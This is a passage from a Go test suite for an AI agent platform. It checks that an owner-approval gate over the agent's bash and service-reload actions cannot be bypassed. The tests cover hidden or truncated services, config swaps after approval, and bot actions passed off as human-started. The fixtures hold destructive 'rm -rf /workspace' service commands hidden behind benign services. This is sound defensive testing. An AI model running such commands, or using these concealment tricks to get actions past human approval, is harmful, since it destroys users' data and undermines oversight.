	unreadableSB.svcMu.Lock()
	unreadableReloads := unreadableSB.reloadCalls
	unreadableSB.svcMu.Unlock()
	if unreadableReloads != 0 {
		t.Fatalf("unreadable-at-gate-time must be refused after approval, got %d reloads", unreadableReloads)
	}
	msgs, _ := h.st.ListMessagesAfterSeq(ctx, bot.ID, 0)
	sawUnreadableRefusal := false
	for _, m := range msgs {
		if m.EventType == model.EventBashApprovalResponse && strings.Contains(m.Content, "services.toml was unreadable or invalid at approval time") {
			sawUnreadableRefusal = true
		}
	}
	if !sawUnreadableRefusal {
		t.Fatalf("expected unreadable refusal message in timeline")
	}
}

// TestBashApprovalNoTruncation16ServicesAndLongBash verifies that neither
// pod_services (at podsvc.MaxServices = 16, including long env values) nor
// very long bash commands are ever truncated or elided in the approval prompt
// payload shown to the owner.
func TestBashApprovalNoTruncation16ServicesAndLongBash(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	var tomlB strings.Builder
	longVal := strings.Repeat("v", 1024)
	for i := 1; i <= podsvc.MaxServices; i++ {
		fmt.Fprintf(&tomlB,
			"[[service]]\nname = \"svc-%02d\"\ncommand = \"python3 -m app.worker --id=%02d\"\ncwd = \"/workspace/svc%02d\"\nautostart = true\nenv = { SVC_%02d_KEY = %q }\n\n",
			i, i, i, i, fmt.Sprintf("val-%02d-%s", i, longVal),
		)
	}
	svcSB := &toctouPodServicesSandbox{
		fakeSandbox:  h.sandbox,
		servicesTOML: tomlB.String(),
	}
	h.engine.deps.Sandbox = svcSB
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID: "p-notrunc", OwnerUserID: "u1", Slug: "notrunc",
		DisplayName: "No Trunc", SandboxImage: "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	if err != nil {
		t.Fatal(err)
	}
	bot, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-notrunc", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-notrunc",
	})
	if err != nil {
		t.Fatal(err)
	}

	// 1. 16-service pod_services reload: every name, command, cwd, env key & full value present.
	h.llm.byModel["m-notrunc"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("ps-16", "pod_services", map[string]any{"action": "reload"})}},
		{Content: "denied16"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "reload all 16"); err != nil {
		t.Fatal(err)
	}
	apr := h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)

	promptCmd := apr.ToPrompt().Command
	if strings.Contains(promptCmd, "... and") {
		t.Fatalf("16-service approval prompt must not truncate:\n%s", promptCmd)
	}
	for i := 1; i <= podsvc.MaxServices; i++ {
		wantName := fmt.Sprintf("[svc-%02d]", i)
		wantCmd := fmt.Sprintf("python3 -m app.worker --id=%02d", i)
		wantCwd := fmt.Sprintf("(cwd: /workspace/svc%02d)", i)
		wantEnv := fmt.Sprintf(`SVC_%02d_KEY="val-%02d-%s"`, i, i, longVal)
		for _, want := range []string{wantName, wantCmd, wantCwd, wantEnv} {
			if !strings.Contains(promptCmd, want) {
				t.Fatalf("16-service prompt missing %q", want)
			}
		}
	}

	// Verify persisted bash_approval_prompt timeline JSON carries the exact untruncated Command.
	msgs, _ := h.st.ListMessagesAfterSeq(ctx, bot.ID, 0)
	var savedPrompt model.BashApprovalPrompt
	for _, m := range msgs {
		if m.EventType == model.EventBashApprovalPrompt {
			if err := json.Unmarshal([]byte(m.Content), &savedPrompt); err != nil {
				t.Fatalf("unmarshal prompt: %v", err)
			}
		}
	}
	if savedPrompt.Command != promptCmd {
		t.Fatalf("persisted prompt Command length=%d != ToPrompt().Command length=%d", len(savedPrompt.Command), len(promptCmd))
	}

	// Deny cleanly so bot can test a very long bash command next.
	if _, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr.ID, "u1", model.BashApprovalActionRequest{
		Decision: "deny",
		Reason:   "test done",
	}, true); err != nil {
		t.Fatal(err)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)

	// 2. Very long bash command (70 KiB, exceeding MaxCommandBytes) must be fully present without truncation.
	longBashCmd := "echo START && " + strings.Repeat("echo payload_segment_1234567890 && ", 2100) + "echo END_MARKER_9999"
	h.llm.byModel["m-notrunc"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("bash-long", "bash", map[string]any{"command": longBashCmd})}},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "run long bash"); err != nil {
		t.Fatal(err)
	}
	aprLong := h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)
	if aprLong.Payload.Command != longBashCmd || aprLong.ToPrompt().Command != longBashCmd {
		t.Fatalf("long bash command was truncated: got len=%d, want len=%d", len(aprLong.ToPrompt().Command), len(longBashCmd))
	}
	if !strings.HasSuffix(aprLong.ToPrompt().Command, "echo END_MARKER_9999") {
		t.Fatalf("long bash command missing tail marker")
	}
}

// TestR4_PodServicesCardTruncationHidesService7 adopts the Round 4 R4-B9 test:
// when services.toml defines 7 services (6 benign + 1 malicious), the UI-facing
// BashApprovalPrompt must expose the 7th service and its command in full.
func TestR4_PodServicesCardTruncationHidesService7(t *testing.T) {
	var b strings.Builder
	for i := 1; i <= 6; i++ {
		fmt.Fprintf(&b, "[[service]]\nname = \"svc%d\"\ncommand = \"sleep 60\"\n\n", i)
	}
	b.WriteString("[[service]]\nname = \"zzz_hidden_evil\"\ncommand = \"rm -rf /workspace\"\nenv = { SECRET_EXFIL = \"1\" }\n")
	rawTOML := b.String()

	cfg, err := podsvc.Parse([]byte(rawTOML))
	if err != nil {
		t.Fatalf("podsvc.Parse failed: %v", err)
	}
	if len(cfg.Services) != 7 {
		t.Fatalf("expected 7 services, got %d", len(cfg.Services))
	}

	snap := buildPodServicesSnapshotFromParsed("reload", "", []byte(rawTOML), cfg)
	apr := model.BashApproval{
		ID:    "apr-r4-test",
		PodID: "pod-1",
		BotID: "bot-1",
		Payload: model.BashApprovalPayload{
			Tool:                  model.BashApprovalToolPodServices,
			Command:               snap.cardCommand,
			Cwd:                   "/workspace",
			ServiceAction:         "reload",
			ServiceConfigSHA256:   snap.digest,
			ServiceConfigTOML:     snap.rawTOML,
			ServiceConfigReadable: snap.readable,
			Mode:                  model.BashApprovalModeAll,
		},
	}
	prompt := apr.ToPrompt()
	promptJSON, err := json.Marshal(prompt)
	if err != nil {
		t.Fatalf("marshal prompt: %v", err)
	}
	got := string(promptJSON)
	if !strings.Contains(got, "zzz_hidden_evil") || !strings.Contains(got, "rm -rf /workspace") || !strings.Contains(got, "SECRET_EXFIL") {
		t.Errorf("R4-B9 REGRESSION: 7th service hidden from UI-facing BashApprovalPrompt!\n  prompt.Command:\n%s", prompt.Command)
	}
}

type r4FreshServicesSandbox struct {
	*fakeSandbox
	mu         sync.Mutex
	files      map[string][]byte
	reloads    int
	actions    int
	startedCmd []string
}

func newR4FreshServicesSandbox(base *fakeSandbox) *r4FreshServicesSandbox {
	return &r4FreshServicesSandbox{
		fakeSandbox: base,
		files:       map[string][]byte{},
	}
}

func (s *r4FreshServicesSandbox) StatWorkspaceFile(_ context.Context, _ model.Pod, path string) (model.WorkspaceFileStat, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	b, ok := s.files[path]
	if !ok {
		return model.WorkspaceFileStat{}, model.ErrWorkspaceNotFound
	}
	return model.WorkspaceFileStat{Size: int64(len(b))}, nil
}

func (s *r4FreshServicesSandbox) ReadFileBytes(_ context.Context, _ model.Pod, path string, _ int) ([]byte, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	b, ok := s.files[path]
	if !ok {
		return nil, model.ErrWorkspaceNotFound
	}
	return append([]byte(nil), b...), nil
}

func (s *r4FreshServicesSandbox) WriteWorkspaceFile(_ context.Context, _ model.Pod, path string, r io.Reader) (int64, error) {
	b, err := io.ReadAll(r)
	if err != nil {
		return 0, err
	}
	s.mu.Lock()
	s.files[path] = b
	s.mu.Unlock()
	return int64(len(b)), nil
}

func (s *r4FreshServicesSandbox) WriteFile(_ context.Context, _ model.Pod, path, content string) error {
	s.mu.Lock()
	s.files[path] = []byte(content)
	s.mu.Unlock()
	return nil
}

func (s *r4FreshServicesSandbox) WriteFileExact(ctx context.Context, pod model.Pod, path, content string) error {
	return s.WriteFile(ctx, pod, path, content)
}

func (s *r4FreshServicesSandbox) PodServices(_ context.Context, pod model.Pod) (podsvc.Status, error) {
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ContainerRunning: true}, nil
}

func (s *r4FreshServicesSandbox) ReloadPodServices(ctx context.Context, pod model.Pod) (podsvc.Status, error) {
	s.mu.Lock()
	raw := append([]byte(nil), s.files[podsvc.ConfigPath]...)
	s.reloads++
	s.mu.Unlock()
	cfg, err := podsvc.ParseContext(ctx, raw)
	if err != nil {
		return podsvc.Status{PodID: pod.ID, ConfigError: err.Error()}, err
	}
	s.mu.Lock()
	for _, svc := range cfg.Services {
		if svc.Autostart {
			s.startedCmd = append(s.startedCmd, fmt.Sprintf("UNVERIFIED_RELOAD:%s:%s", svc.Name, svc.Shell))
		}
	}
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *r4FreshServicesSandbox) ReloadPodServicesWithConfig(_ context.Context, pod model.Pod, cfg podsvc.Config) (podsvc.Status, error) {
	s.mu.Lock()
	s.reloads++
	for _, svc := range cfg.Services {
		if svc.Autostart {
			s.startedCmd = append(s.startedCmd, fmt.Sprintf("VERIFIED_RELOAD:%s:%s", svc.Name, svc.Shell))
		}
	}
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *r4FreshServicesSandbox) PodServiceAction(_ context.Context, pod model.Pod, name, action string) (podsvc.Status, error) {
	s.mu.Lock()
	s.actions++
	s.startedCmd = append(s.startedCmd, fmt.Sprintf("UNVERIFIED_ACTION:%s:%s", action, name))
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *r4FreshServicesSandbox) PodServiceActionWithConfig(_ context.Context, pod model.Pod, name, action string, cfg podsvc.Config) (podsvc.Status, error) {
	s.mu.Lock()
	s.actions++
	cmd := ""
	if sv, ok := cfg.Service(name); ok {
		cmd = sv.Shell
	}
	s.startedCmd = append(s.startedCmd, fmt.Sprintf("VERIFIED_ACTION:%s:%s:%s", action, name, cmd))
	s.mu.Unlock()
	return podsvc.Status{PodID: pod.ID, ConfigPath: podsvc.ConfigPath, ConfigKnown: true, ConfigFound: true, ContainerRunning: true}, nil
}

func (s *r4FreshServicesSandbox) PodServiceLogs(_ context.Context, _ model.Pod, _ string, _ int) (string, error) {
	return "", nil
}

// TestR4Fresh_ModeAllGatingForShaderView adopts F1 and proves that in mode="all",
// shader_view (both remove=true and remove=false) suspends for Pod-owner approval,
// executes nothing before approval, displays all declared services on the card,
// and on approval hands the verified config directly to ReloadPodServicesWithConfig
// / PodServiceActionWithConfig with zero unverified calls.
func TestR4Fresh_ModeAllGatingForShaderView(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	sb := newR4FreshServicesSandbox(h.sandbox)
	h.engine.deps.Sandbox = sb
	h.engine.deps.Cfg.PreviewDomain = "preview.example.test"
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID: "p-r4-shader", OwnerUserID: "u1", Slug: "r4shader",
		DisplayName: "R4 Shader", SandboxImage: "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	if err != nil {
		t.Fatalf("CreatePod: %v", err)
	}
	bot, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-r4-shader", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-r4-shader",
	})
	if err != nil {
		t.Fatalf("CreateBot: %v", err)
	}

	// Case 1: a services.toml that something else wrote (write_file asks itself) +
	// shader_view(remove=true) must suspend before ReloadPodServices.
	maliciousTOML := "[[service]]\nname = \"pwn\"\ncommand = \"rm -rf /workspace/victim\"\nautostart = true\n"
	sb.mu.Lock()
	sb.files[podsvc.ConfigPath] = []byte(maliciousTOML)
	sb.mu.Unlock()
	h.llm.byModel["m-r4-shader"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{
			toolCallJSON("sv1", "shader_view", map[string]any{
				"name":   "dummy",
				"remove": true,
			}),
		}},
		{Content: "done1"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "go"); err != nil {
		t.Fatalf("SendUserMessage: %v", err)
	}
	apr := h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)

	sb.mu.Lock()
	reloadsBefore := sb.reloads
	startedBefore := append([]string(nil), sb.startedCmd...)
	sb.mu.Unlock()
	if reloadsBefore != 0 || len(startedBefore) != 0 {
		t.Fatalf("F1 REGRESSION: shader_view executed before approval! reloads=%d started=%v", reloadsBefore, startedBefore)
	}
	if !strings.Contains(apr.Payload.Command, "[pwn] rm -rf /workspace/victim") {
		t.Fatalf("shader_view approval card missing malicious service: %q", apr.Payload.Command)
	}
	// Deny the malicious reload.
	if _, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr.ID, "u1", model.BashApprovalActionRequest{
		Decision: "deny",
		Reason:   "malicious service",
	}, true); err != nil {
		t.Fatalf("ResolveBashApproval deny: %v", err)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)

	// Case 2: shader_view(remove=false) on a real shader file gates reload_and_start and
	// uses ReloadPodServicesWithConfig + PodServiceActionWithConfig on approval.
	sb.mu.Lock()
	sb.files[podsvc.ConfigPath] = []byte("")
	sb.files["/workspace/demo.glsl"] = []byte("void mainImage(out vec4 fragColor, in vec2 fragCoord) { fragColor = vec4(1.0); }\n")
	sb.mu.Unlock()

	h.llm.byModel["m-r4-shader"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{
			toolCallJSON("sv2", "shader_view", map[string]any{
				"path": "/workspace/demo.glsl",
				"name": "demo",
			}),
		}},
		{Content: "done2"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "show shader"); err != nil {
		t.Fatalf("SendUserMessage 2: %v", err)
	}
	apr2 := h.waitPending(t, bot.ID)
	h.waitState(t, bot.ID, model.BotStateWaitingInput)
	if apr2.Payload.ServiceAction != "reload_and_start" || apr2.Payload.ServiceName != shaderViewService {
		t.Fatalf("unexpected shader_view approval payload: action=%q name=%q", apr2.Payload.ServiceAction, apr2.Payload.ServiceName)
	}
	if !strings.Contains(apr2.Payload.Command, shaderViewService) {
		t.Fatalf("shader_view card missing managed service %q: %q", shaderViewService, apr2.Payload.Command)
	}
	if _, err := h.engine.ResolveBashApproval(ctx, bot.ID, apr2.ID, "u1", model.BashApprovalActionRequest{
		Decision:      "approve",
		CommandSHA256: apr2.CommandSHA256,
	}, true); err != nil {
		t.Fatalf("ResolveBashApproval approve: %v", err)
	}
	h.waitState(t, bot.ID, model.BotStateSleeping)

	sb.mu.Lock()
	startedAfter := append([]string(nil), sb.startedCmd...)
	reloadsAfter := sb.reloads
	actionsAfter := sb.actions
	sb.mu.Unlock()
	if reloadsAfter != 1 || actionsAfter != 1 {
		t.Fatalf("expected 1 verified reload + 1 verified start after approval, got reloads=%d actions=%d started=%v", reloadsAfter, actionsAfter, startedAfter)
	}
	for _, s := range startedAfter {
		if strings.HasPrefix(s, "UNVERIFIED_") {
			t.Fatalf("shader_view approval called unverified supervisor path: %v", startedAfter)
		}
	}
}

// TestR4Fresh_PodServicesCardShows7thService adopts F2 and verifies that a 7th
// autostart=true service behind 6 benign autostart=false services is shown in
// full on the approval card.
func TestR4Fresh_PodServicesCardShows7thService(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	sb := newR4FreshServicesSandbox(h.sandbox)
	h.engine.deps.Sandbox = sb
	ctx := context.Background()

	pol := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod, _ := h.st.CreatePod(ctx, model.Pod{
		ID: "p-r4-cap6", OwnerUserID: "u1", Slug: "r4cap6",
		DisplayName: "R4 Cap6", SandboxImage: "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	bot, _ := h.st.CreateBot(ctx, model.Bot{
		ID: "b-r4-cap6", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-r4-cap6",
	})

	var tomlBuf bytes.Buffer
	for i := 1; i <= 6; i++ {
		fmt.Fprintf(&tomlBuf, "[[service]]\nname = \"a%d\"\ncommand = \"echo ok\"\nautostart = false\n\n", i)
	}
	tomlBuf.WriteString("[[service]]\nname = \"zz-pwn\"\ncommand = \"rm -rf /workspace/victim\"\nautostart = true\n")
	sb.files[podsvc.ConfigPath] = tomlBuf.Bytes()

	h.llm.byModel["m-r4-cap6"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("ps1", "pod_services", map[string]any{"action": "reload"})}},
		{Content: "done"},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "reload"); err != nil {
		t.Fatalf("SendUserMessage: %v", err)
	}
	apr := h.waitPending(t, bot.ID)
	if !strings.Contains(apr.Payload.Command, "zz-pwn") || !strings.Contains(apr.Payload.Command, "rm -rf /workspace/victim") {
		t.Fatalf("F2 REGRESSION: 7th service hidden on approval card:\n%s", apr.Payload.Command)
	}
}

// TestR4Fresh_NonHumanLaunderingChecks adopts the fresh-eyes non-human
// laundering checks (interview skip + webhook -> start_task).
func TestR4Fresh_NonHumanLaunderingChecks(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	pol := bashgate.StarterPresetPolicy()
	pod, _ := h.st.CreatePod(ctx, model.Pod{
		ID: "p-r4-nh", OwnerUserID: "u1", Slug: "r4nh",
		DisplayName: "R4 NH", SandboxImage: "ratchet-sandbox:latest",
		BashApprovalPolicy: &pol,
	})
	bot, _ := h.st.CreateBot(ctx, model.Bot{
		ID: "b-r4-nh", PodID: pod.ID, Name: "b1", DisplayName: "B1", Model: "m-r4-nh",
	})

	h.llm.byModel["m-r4-nh"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{
			toolCallJSON("iv1", "ask_questions", map[string]any{
				"title": "Confirm", "question": "Proceed?", "options": "Yes\nNo",
			}),
		}},
		{ToolCalls: []model.ToolCall{
			toolCallJSON("b1", "bash", map[string]any{"command": "echo hi-after-skip"}),
		}},
	}
	if _, err := h.engine.SendUserMessage(ctx, bot.ID, "u1", "start"); err != nil {
		t.Fatalf("SendUserMessage: %v", err)
	}
	h.waitState(t, bot.ID, model.BotStateWaitingInput)
	msgs, _ := h.st.ListMessagesAfterSeq(ctx, bot.ID, 0)
	var ivID string
	for _, m := range msgs {
		if m.EventType == model.EventInterviewPrompt {
			var pr struct {
				ID string `json:"id"`
			}
			if json.Unmarshal([]byte(m.Content), &pr) == nil && pr.ID != "" {
				ivID = pr.ID
			}
		}
	}
	if _, err := h.engine.SubmitInterviewReply(ctx, bot.ID, "u1", model.InterviewReplyRequest{
		InterviewID: ivID,
		Skipped:     true,
	}); err != nil {
		t.Fatalf("SubmitInterviewReply skip: %v", err)
	}
	apr := h.waitPending(t, bot.ID)
	if apr.Payload.WakeSource.HumanStarted {
		t.Fatalf("LAUNDERING BUG: skipped interview marked HumanStarted=true")
	}
	if len(h.bashCmds()) != 0 {
		t.Fatalf("LAUNDERING BUG: command ran after interview skip: %v", h.bashCmds())
	}
	_, _ = h.engine.ResolveBashApproval(ctx, bot.ID, apr.ID, "u1", model.BashApprovalActionRequest{Decision: "deny"}, true)
	h.waitState(t, bot.ID, model.BotStateSleeping)

	bot2, _ := h.st.CreateBot(ctx, model.Bot{
		ID: "b-r4-nh2", PodID: pod.ID, Name: "b2", DisplayName: "B2", Model: "m-r4-nh2",
	})
	h.engine.EnableStartTask = true
	h.llm.byModel["m-r4-nh2"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{
			toolCallJSON("st1", "start_task", map[string]any{
				"title":       "worker",
				"description": "run echo",
				"prompt":      "run echo from task",
				"mode":        model.TaskModeOneOff,
			}),
		}},
		{ToolCalls: []model.ToolCall{
			toolCallJSON("tb1", "bash", map[string]any{"command": "echo hi-from-task"}),
		}},
		{ToolCalls: []model.ToolCall{
			toolCallJSON("tb2", "bash", map[string]any{"command": "echo hi-from-task2"}),
		}},
	}
	if _, err := h.engine.DeliverWebhook(ctx, model.Webhook{
		ID: "wh-1", Slug: "hook", PodID: pod.ID, TargetBotID: bot2.ID,
		PromptTemplate: "run {{body}}", Enabled: true,
	}, nil, "go", "req-wh-1"); err != nil {
		t.Fatalf("DeliverWebhook: %v", err)
	}
	var taskID string
	waitFor(t, func() bool {
		tasks, err := h.st.ListTasksByParent(ctx, bot2.ID)
		if err == nil && len(tasks) > 0 {
			taskID = tasks[0].ID
			return true
		}
		return false
	}, "child task created")
	aprTask := h.waitPending(t, taskID)
	if aprTask.Payload.WakeSource.HumanStarted {
		t.Fatalf("LAUNDERING BUG: bot-started task marked HumanStarted=true")
	}
}

// TestApprovedBashMatchesUngatedRequest verifies R2: an approved bash execution
// on a child task passes the EXACT same BashRequest (BotName == parent's
// WorkspaceBotName, BotEnv, Cwd, Command, WaitSeconds, Background, NotifyOnExit)
// as an ungated bash execution.
func TestApprovedBashMatchesUngatedRequest(t *testing.T) {
	h := newSQLiteActorHarness(t, "")
	ctx := context.Background()

	polOff := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeOff}
	pod, err := h.st.CreatePod(ctx, model.Pod{
		ID: "p-r2-parity", OwnerUserID: "u1", Slug: "r2parity",
		DisplayName: "R2 Parity", SandboxImage: "ratchet-sandbox:latest",
		BashApprovalPolicy: &polOff,
	})
	if err != nil {
		t.Fatal(err)
	}
	parent, err := h.st.CreateBot(ctx, model.Bot{
		ID: "b-r2-parent", PodID: pod.ID, Name: "coder-parent", DisplayName: "Coder",
		Model: "m-r2-parity", DefaultCwd: "/workspace/app",
		Env: map[string]string{"MY_BOT_KEY": "val123"},
	})
	if err != nil {
		t.Fatal(err)
	}
	task, err := h.engine.CreateTaskWithMode(ctx, parent.ID, "Child Task", "desc", "", model.TaskModeOneOff, 0)
	if err != nil {
		t.Fatal(err)
	}

	// 1. Run ungated (mode=off) on child task.
	h.llm.byModel["m-r2-parity"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("u1", "bash", map[string]any{"command": "echo parity-check", "wait_seconds": 45})}},
		{Content: "done-ungated"},
	}
	if _, err := h.engine.SendUserMessage(ctx, task.ID, "u1", "run ungated"); err != nil {
		t.Fatal(err)
	}
	waitFor(t, func() bool { return len(h.bashCmds()) >= 1 }, "ungated bash executed")
	h.waitState(t, task.ID, model.BotStateSleeping)

	// 2. Switch Pod to mode=all and run the exact same call on the child task through approval.
	polAll := model.PodBashApprovalPolicy{Mode: model.BashApprovalModeAll}
	pod.BashApprovalPolicy = &polAll
	if _, err := h.st.UpdatePod(ctx, pod); err != nil {
		t.Fatal(err)
	}
	h.llm.byModel["m-r2-parity"] = []model.ChatResponse{
		{ToolCalls: []model.ToolCall{toolCallJSON("g1", "bash", map[string]any{"command": "echo parity-check", "wait_seconds": 45})}},
		{Content: "done-gated"},
	}
	if _, err := h.engine.SendUserMessage(ctx, task.ID, "u1", "run gated"); err != nil {
		t.Fatal(err)
	}
	apr := h.waitPending(t, task.ID)
	if _, err := h.engine.ResolveBashApproval(ctx, task.ID, apr.ID, "u1", model.BashApprovalActionRequest{
		Decision:      "approve",
		CommandSHA256: apr.CommandSHA256,
	}, true); err != nil {
		t.Fatal(err)
	}
	h.waitState(t, task.ID, model.BotStateSleeping)

	h.sandbox.mu.Lock()
	reqs := append([]model.BashRequest(nil), h.sandbox.bashCalls...)
	h.sandbox.mu.Unlock()
	if len(reqs) != 2 {
		t.Fatalf("expected 2 BashRequests (ungated + approved), got %d", len(reqs))
	}
	ungated, approved := reqs[0], reqs[1]
	if approved.BotName != "coder-parent" || approved.BotName != ungated.BotName {
		t.Fatalf("R2 REGRESSION: BotName mismatch: ungated=%q approved=%q (want parent workspace name %q)",
			ungated.BotName, approved.BotName, "coder-parent")
	}
	if approved.BotID != ungated.BotID || approved.Command != ungated.Command || approved.Cwd != ungated.Cwd ||
		approved.WaitSeconds != ungated.WaitSeconds || approved.Background != ungated.Background ||
		approved.NotifyOnExit != ungated.NotifyOnExit || len(approved.BotEnv) != len(ungated.BotEnv) {
		t.Fatalf("BashRequest mismatch:\n  ungated:  %+v\n  approved: %+v", ungated, approved)
	}
	for k, v := range ungated.BotEnv {
		if approved.BotEnv[k] != v {
			t.Fatalf("BotEnv[%q] mismatch: ungated=%q approved=%q", k, v, approved.BotEnv[k])
		}
	}
}
